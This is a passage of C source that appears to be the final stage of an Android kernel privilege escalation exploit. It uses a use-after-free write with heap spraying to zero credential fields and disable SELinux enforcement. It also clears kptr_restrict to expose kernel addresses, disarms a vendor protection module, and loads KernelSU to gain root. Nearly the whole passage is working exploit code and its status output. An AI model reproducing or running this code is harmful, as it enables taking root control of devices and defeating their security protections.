            if (!skip_fsuid) {
                (void)direct_uaf_write_syn(R + CRED_FSUID, spray_n,
                                           spread_ms);
                spray_drain();
            }
            memset(ids, 0, sizeof ids);
            wg = write(go, "U", 1);
            we = errno;
            if (wg == 1 && read_full(st, ids, sizeof(ids)) == 0) {
                printf("[*] post-fsuid round %d ids uid=%u euid=%u gid=%u "
                       "egid=%u fsuid=%u%s\n", round + 1, ids[0], ids[1],
                       ids[2], ids[3], ids[4],
                       skip_fsuid ? " (store skipped)" : "");
                if (skip_fsuid) {
                    printf("[*] child alive, fsuid store skipped\n");
                    break;
                }
                if (ids[4] == 0)
                    fsuid_ok = 1;
            } else {
                int ws = 0;
                pid_t wr = waitpid(child, &ws, WNOHANG | WUNTRACED);

                if (wr == child)
                    printf("[-] post-fsuid round %d: child exited ws=%#x "
                           "(sig=%d state=%c write=%zd errno=%d)\n", round + 1,
                           ws, WIFSIGNALED(ws) ? WTERMSIG(ws) : 0,
                           child_state(child), wg, we);
                else
                    printf("[-] post-fsuid round %d: child alive, no reply "
                           "(state=%c write=%zd errno=%d waitpid=%d)\n",
                           round + 1, child_state(child), wg, we, (int)wr);
                break;
            }
        }
    }
    for (int round = 0; round < 4 && !avc_ok; round++) {
        struct {
            uint64_t node;
            uint32_t open_ok;
            uint32_t oerr;
            uint32_t fsuid;
        } rb = { 0, 0, 0, 0 };
        uint32_t enf = 0xffffffffu;

        if (write(go, "B", 1) != 1) {
            fprintf(stderr, "[-] avc: cmd write failed errno=%d\n", errno);
            break;
        }
        if (read_full(st, &rb, sizeof(rb)) != 0) {
            int ws = 0;
            pid_t wr = waitpid(child, &ws, WNOHANG | WUNTRACED);

            printf("[-] avc: reply failed waitpid=%d ws=%#x sig=%d state=%c\n",
                   (int)wr, ws, WIFSIGNALED(ws) ? WTERMSIG(ws) : 0,
                   child_state(child));
            break;
        }
        printf("[*] avc: round %d open=%u errno=%u fsuid=%u node=%#llx\n",
               round + 1, rb.open_ok, rb.oerr, rb.fsuid,
               (unsigned long long)rb.node);
        if (!rb.open_ok) {
            (void)direct_uaf_write_syn(R + CRED_FSUID, spray_n, spread_ms);
            spray_drain();
            continue;
        }
        if (!rb.node) {
            printf("[-] avc: no node address\n");
            break;
        }
        for (int t = 0; t < 4 && !avc_ok; t++) {
            (void)direct_uaf_write(rb.node + AVC_FLAGS, spray_n, spread_ms);
            spray_drain();
            if (write(go, "R", 1) != 1)
                break;
            if (read_full(st, &enf, sizeof(enf)) != 0)
                break;
            printf("[*] avc: flags retry %d enforce=%u\n", t + 1, enf);
            if (enf == 0)
                avc_ok = 1;
        }
        if (!avc_ok)
            break;
    }
    if (!avc_ok) {
        fprintf(stderr, "[-] avc: setenforce grant failed\n");
        return 1;
    }
    printf("[+] avc: shell setenforce granted\n");
    printf("[t] permissive t=%ld ms\n", now_ms() - t_start);
    (void)fsync(1);

    /* Let the last AVC fire's asynchronous uhid teardown settle before the
     * next reclaim; interleaving two sprays makes the pad hit garbage. */
    usleep(200000);

    /* 7. Clear the kptr_restrict sysctl global with the SYN zero word.
     *     ksuinit's kallsyms parser de-obfuscates /proc/kallsyms through
     *     kptr_restrict; with the global at 0 (and perf_event_paranoid
     *     <= 1 on this build) the file reports real addresses.  The same
     *     parser also *writes* the sysctl unconditionally, and
     *     proc_sys_permission()/test_perm() only grants that write to
     *     euid 0, which this endgame cannot use (vr.ko's uid-0 check).
     *     ksu_boot therefore redirects that one path constant to the
     *     world-writable stand-in (KSU_KPTR_CONF); this store only makes
     *     the kernel value 0.  The +4 dword is the low half of ptr_key
     *     (the %p hash key), which the 8-byte store clears as well. */
    {
        unsigned long long kptr = SYM_KPTR_RESTRICT + slide;

        /* The pad hit is probabilistic (see the spray notes above), and a
         * miss leaves /proc/kallsyms with zeroed addresses, which makes both
         * the vrpatch and ksud stages fail.  This first clear covers the
         * non-gated firmware; gated firmware repeats it after the child's
         * gate step (see step 9b). */
        (void)parent_kptr_zero(kptr, spray_n, spread_ms);
        (void)fsync(1);
    }

    /* 7b. vr.ko: remove the exit-time probe before anything with fresh root
     *     creds is spawned, exactly where DirtyFrag runs its W1c stage.  The
     *     write is the same SYN zero word as above; a failure stops the run
     *     because a live guard would kill the loader. */
    if (ksu_ready && !vr_skip_diag() && vr_disarm(slide, spray_n, spread_ms) != 0) {
        fprintf(stderr, "[-] vr: disarm failed, aborting before the load\n");
        (void)kill(child, SIGKILL);
        return 1;
    }

    /* 8. Hand the KSU stage its slide and the staged ksud path; the command
     *    pipe is dead after the domain move, so it is a file. */
    if (ksu_ready) {
        int kf = open("/data/local/tmp/ksu.cfg",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (kf >= 0) {
            char kb[720];
            int kn = snprintf(kb, sizeof kb, "ksud %#llx %ld %ld %s\n",
                              slide, spray_n, spread_ms, ksud_path);

            (void)!write(kf, kb, (size_t)kn);
            close(kf);
        }
    }

    /* 9. Release the child: it was blocked in read(3) with the shell
     *    domain checked at syscall entry, so this byte is delivered
     *    regardless of later changes.  go.flag then lets it run the KSU
     *    stage. */
    printf("[*] releasing child (flag-gated)\n");
    printf("[t] child release t=%ld ms\n", now_ms() - t_start);
    (void)!write(go, "X", 1);
    {
        int gg = open("/data/local/tmp/go.flag",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (gg >= 0) {
            (void)!write(gg, "1", 1);
            close(gg);
        }
    }

    /* 9b. Gated firmware: the child clears the module gate first, then
     *     parks.  Wait for its marker, repeat the kptr clear from this
     *     process (its SYN store is the one that lands on this slab
     *     state), and release the child into the KSU stage. */
    if (ksu_ready && cfg.kprobe_table && cfg.load_module &&
        cfg.module_notify_list) {
        long dl = now_ms() + 15000;
        int seen = 0;

        while (now_ms() < dl) {
            if (cve_out_has("/data/local/tmp/cve99491.ksu.out",
                            "CVE_KPTR_GATE_DONE")) {
                seen = 1;
                break;
            }
            usleep(50000);
        }
        if (!seen)
            printf("[!] gate: child marker timeout, clearing kptr anyway\n");
        {
            unsigned long long kptr = SYM_KPTR_RESTRICT + slide;

            (void)parent_kptr_zero(kptr, spray_n, spread_ms);
        }
        (void)cve_flag_set("/data/local/tmp/kptr.ok");
        printf("[kptr-flag] set t=%ld\n", now_ms());
        (void)fsync(1);
    }

    /* 10. The child execs ksud late-load inside the permissive window;
     *     ksud extracts, patches and loads the module, and the watchdog
     *     restores Enforcing once it appears. */
    int child_reaped = 0, child_status = 0;
    {
        long dl = now_ms() + 180000;
        int hd_done = 0;

        while (now_ms() < dl) {
            int kf = open("/data/local/tmp/cve99491.ksu.out", O_RDONLY);
            int ws = 0;

            if (kf >= 0) {
                char kb[4096];
                off_t sz = lseek(kf, 0, SEEK_END);
                off_t start = sz > (off_t)sizeof(kb) - 1
                                  ? sz - ((off_t)sizeof(kb) - 1) : 0;
                ssize_t kn = -1;

                /* The hd/ksu markers are at the end, and the log can exceed
                 * the 4 KiB read window on a verbose run. */
                if (sz >= 0 && lseek(kf, start, SEEK_SET) == start)
                    kn = read(kf, kb, sizeof(kb) - 1);
                close(kf);
                if (kn > 0) {
                    kb[kn] = 0;
                    /* hdpatch neutralised the restore stores: now the
                     * parent's SYN store can land a zero that stays.
                     * The child parks on hd.ok, so the two UAF users never
                     * overlap. */
                    if (!hd_done && strstr(kb, "CVE_HD_DONE")) {
                        unsigned long long kptr = SYM_KPTR_RESTRICT + slide;

                        hd_done = 1;
                        /* The restore stores are patched now, so a value
                         * already at 0 stays there; skip the extra UAF
                         * store unless it is actually non-zero. */
                        if (read_sysctl_int(
                                "/proc/sys/kernel/kptr_restrict") == 0) {
                            printf("[hd] kptr already 0, skip parent store\n");
                            (void)fsync(1);
                        } else {
                            printf("[hd] parent re-zero start t=%ld\n",
                                   now_ms());
                            (void)fsync(1);
                            (void)parent_kptr_zero(kptr, spray_n, spread_ms);
                        }
                        (void)cve_flag_set("/data/local/tmp/hd.ok");
                    }
                    if (strstr(kb, "KSU_DONE"))
                        break;
                }
            }
            /* ksud execve()s over the oracle child, so the child exit and
             * /proc/modules are the only completion signals in that mode. */
            if (kernel_module_live()) {
                t_root = now_ms();
                break;
            }
            if (waitpid(child, &ws, WNOHANG) == child) {
                child_reaped = 1;
                child_status = ws;
                printf("[*] ksu child exited status=%#x (sig=%d code=%d)\n",
                       ws, WIFSIGNALED(ws) ? WTERMSIG(ws) : 0,
                       WIFEXITED(ws) ? WEXITSTATUS(ws) : -1);
                break;
            }
            usleep(200000);
        }
        int klive = kernel_module_live();

        if (klive && !t_root)
            t_root = now_ms();

        /* The child execve()d the loader; once it exits (or the module
         * shows up) there is no reason to keep the window open.  Restore
         * here instead of relying on the watchdog poll, so a loader that
         * exits without a module cannot leave the device permissive. */
        enforce_on();
        printf("[*] ksu stage finished (kernelsu live=%d)\n", klive);
        printf("[*] enforce restored by parent: %d\n",
               selinux_enforce_now());
        printf("[t] ksu stage t=%ld ms\n", now_ms() - t_start);
        (void)fsync(1);
    }
    /* Wait for the loader to exit and its log to settle instead of a fixed
     * 2 s sleep.  The common case (ksud forks its worker and exits) finishes
     * in a few hundred ms; a still-growing log keeps us here up to 2 s. */
    {
        long dl = now_ms() + 2000;
        off_t last_sz = -1;
        int stable = 0;

        while (now_ms() < dl) {
            struct stat st;
            off_t sz = stat("/data/local/tmp/cve99491.ksu.out", &st) == 0
                           ? st.st_size : -1;

            if (!child_reaped) {
                pid_t r = waitpid(child, &child_status, WNOHANG);

                if (r == child) {
                    child_reaped = 1;
                    printf("[+] child exited status=%#x\n", child_status);
                }
            }
            if (sz >= 0 && sz == last_sz)
                stable++;
            else {
                last_sz = sz;
                stable = 0;
            }
            if ((child_reaped && stable >= 4) || stable >= 10)
                break;
            usleep(50000);
        }
        if (child_reaped)
            usleep(100000);
    }
    /* Leave the loader log on device and echo its tail: the module-init
     * result is at the end, while ksud's kallsyms output can be long. */
    {
        static char pb[8192];
        int pf = open("/data/local/tmp/cve99491.ksu.out", O_RDONLY);

        if (pf >= 0) {
            off_t sz = lseek(pf, 0, SEEK_END);
            off_t start = 0;

            if (sz > (off_t)sizeof(pb) - 1)
                start = sz - ((off_t)sizeof(pb) - 1);
            if (lseek(pf, start, SEEK_SET) == start) {
                ssize_t pn = read(pf, pb, sizeof(pb) - 1);

                if (pn > 0) {
                    pb[pn] = 0;
                    printf("---- cve99491.ksu.out%s ----\n%s\n"
                           "---------------------\n",
                           start > 0 ? " (tail)" : "", pb);
                }
            }
            close(pf);
        }
        unlink("/data/local/tmp/go.flag");
    }
    if (!child_reaped) {
        for (int w = 0; w < 30; w++) {
            pid_t r = waitpid(child, &child_status, WNOHANG);

            if (r == child) {
                child_reaped = 1;
                printf("[+] child exited status=%#x\n", child_status);
                break;
            }
            usleep(100000);
        }
    }
    spray_release();
    if (t_root > 0) {
        long ms = t_root - t_start;

        printf("[+] escalate time: %ld.%03lds\n", ms / 1000, ms % 1000);
    }
    printf("[t] uaf writes=%ld total=%ld ms\n", g_uaf_write_calls,
           g_uaf_write_ms);
    printf("[t] return t=%ld ms\n", now_ms() - t_start);
    printf("[+] done\n");
    return 0;
}
